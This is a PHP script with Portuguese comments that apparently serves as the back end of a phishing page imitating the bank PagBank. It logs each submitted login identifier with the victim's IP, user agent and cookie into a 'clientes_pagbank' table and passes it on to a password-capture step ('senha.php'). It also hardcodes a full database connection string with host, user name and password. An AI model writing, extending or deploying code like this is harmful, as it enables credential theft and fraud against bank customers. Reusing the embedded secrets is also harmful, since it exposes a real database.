<?php
session_start();

// Conecta ao banco dependendo do ambiente (Heroku ou local)
$DATABASE_URL = getenv("DATABASE_URL");

if ($DATABASE_URL) {
    // Ambiente Heroku
    $db = pg_connect($DATABASE_URL);
} else {
    // Ambiente local — ajuste os dados conforme necessário
    $db = pg_connect("host=cd7f19r8oktbkp.cluster-czrs8kj4isg7.us-east-1.rds.amazonaws.com port=5432 dbname=de3nhd2osd4jko user=u974ongr8md5qc password=p68932741a8bb7b2b28fced15dae4143f8721c875a7dfa625405c09b198d9c632");
}

if ($db && $_SERVER["REQUEST_METHOD"] === "POST" && isset($_POST['identificador'])) {
    // --- DADOS EXISTENTES (sem alteração) ---
    $identificador = $_POST['identificador'];
    $ip = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    $ua = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconhecido';

    // Gera cliente_id único e curto (8 caracteres hex)
    $cliente_id = bin2hex(random_bytes(4)); 

    // --- ALTERAÇÃO 1: LER O VALOR DO COOKIE ---
    // Pega o valor do cookie que foi gerado em login-desktop.php
    $cookie_value = $_COOKIE['identificador_cliente'] ?? null;

    // Salva na sessão para uso em senha.php (sem alteração)
    $_SESSION['cliente_id'] = $cliente_id;
    $_SESSION['identificador'] = $identificador;

    // --- ALTERAÇÃO 2: ATUALIZAR A QUERY SQL ---
    // Adicionamos a coluna "identificador_cookie" e o parâmetro $5
    $query = "INSERT INTO clientes_pagbank (cliente_id, identificador, ip, user_agent, identificador_cookie)
              VALUES ($1, $2, $3, $4, $5)";
    
    // --- ALTERAÇÃO 3: ADICIONAR O VALOR DO COOKIE NA EXECUÇÃO ---
    // Adicionamos a variável $cookie_value ao final do array de parâmetros
    pg_query_params($db, $query, [$cliente_id, $identificador, $ip, $ua, $cookie_value]);
}
?>